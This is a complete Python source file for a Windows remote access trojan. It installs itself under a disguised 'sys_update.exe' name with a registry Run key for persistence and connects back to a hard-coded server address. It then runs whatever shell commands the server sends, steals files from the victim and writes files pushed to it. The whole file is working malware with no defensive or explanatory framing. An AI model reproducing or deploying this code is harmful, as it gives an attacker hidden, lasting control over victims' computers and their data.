import socket
import subprocess
import os
import platform
import shutil
import winreg
import time

SERVER_IP = '192.168.220.128'
PORT = 8080

def establish_persistence():
    try:
        path = os.path.realpath(__file__)
        location = os.environ["appdata"] + "\\sys_update.exe"
        if not os.path.exists(location):
            shutil.copyfile(path, location)
            key = winreg.HKEY_CURRENT_USER
            key_value = r"Software\Microsoft\Windows\CurrentVersion\Run"
            open_key = winreg.OpenKey(key, key_value, 0, winreg.KEY_ALL_ACCESS)
            winreg.SetValueEx(open_key, "SysUpdate", 0, winreg.REG_SZ, location)
            winreg.CloseKey(open_key)
    except: pass

def is_admin():
    try:
        import ctypes
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except:
        return False

def connect():
    while True: # Retry loop if server isn't up
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((SERVER_IP, PORT))
            break
        except:
            time.sleep(5)

    while True:
        try:
            command = s.recv(1024).decode()
            if command == 'exit': break

            elif command == 'pwd':
                s.send(os.getcwd().encode())

            elif command == 'whoami':
                priv = "Admin" if is_admin() else "Standard User"
                s.send(f"User: {platform.node()} | Privs: {priv}".encode())

            elif command.startswith('cd '):
                try:
                    os.chdir(command[3:])
                    s.send(f"Dir: {os.getcwd()}".encode())
                except Exception as e:
                    s.send(str(e).encode())

            elif command.startswith('grab'):
                try:
                    path = command.split('*')[1]
                    with open(path, 'rb') as f:
                        for chunk in iter(lambda: f.read(4096), b''):
                            s.send(chunk)
                    time.sleep(1)
                    s.send(b'DONE_EOF_MARKER')
                except Exception as e:
                    s.send(f"Error: {str(e)}".encode())

            elif command.startswith('send'):
                try:
                    _, dest_path, file_name = command.split("*")
                    full_path = os.path.join(dest_path, file_name)
                    with open(full_path, 'wb') as f:
                        while True:
                            data = s.recv(4096)
                            if data.endswith(b'DONE_EOF_MARKER'):
                                f.write(data.replace(b'DONE_EOF_MARKER', b''))
                                break
                            f.write(data)
                    s.send(f"[+] Received {file_name}".encode())
                except Exception as e:
                    s.send(f"Error: {str(e)}".encode())

            else:
                proc = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
                output = proc.stdout.read() + proc.stderr.read()
                s.send(output if output else b"Done (No output).")
        except:
            break
    s.close()

if __name__ == "__main__":
    establish_persistence()
    connect()
